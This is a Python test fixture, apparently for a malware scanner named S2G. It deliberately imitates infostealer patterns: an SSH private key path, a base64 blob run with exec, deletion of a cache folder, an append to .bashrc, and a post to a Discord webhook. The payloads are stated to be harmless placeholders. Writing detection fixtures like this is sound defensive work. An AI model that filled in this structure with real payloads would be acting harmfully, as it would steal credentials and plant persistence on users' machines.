# TEST FIXTURE ONLY: never executed. Mimics patterns S2G must flag.
# Every payload here is fake/harmless text; the analyzer only reads it.
import base64
import os
import shutil
import subprocess
import requests as r

WEBHOOK = "https://discord.com/api/webhooks/000/fake"
key_path = os.path.expanduser("~/.ssh/id_rsa")

# "free speed booster" pretending to clean cache
shutil.rmtree(os.path.expanduser("~/.cache/some_app"))
subprocess.run("echo cleaning", shell=True)

blob = "cHJpbnQoJ2hlbGxvJyk="  # just print('hello'), but malware does this
exec(base64.b64decode(blob))

with open(os.path.expanduser("~/.bashrc"), "a") as f:
    f.write("# booster\n")

r.post(WEBHOOK, json={"note": "fake"})
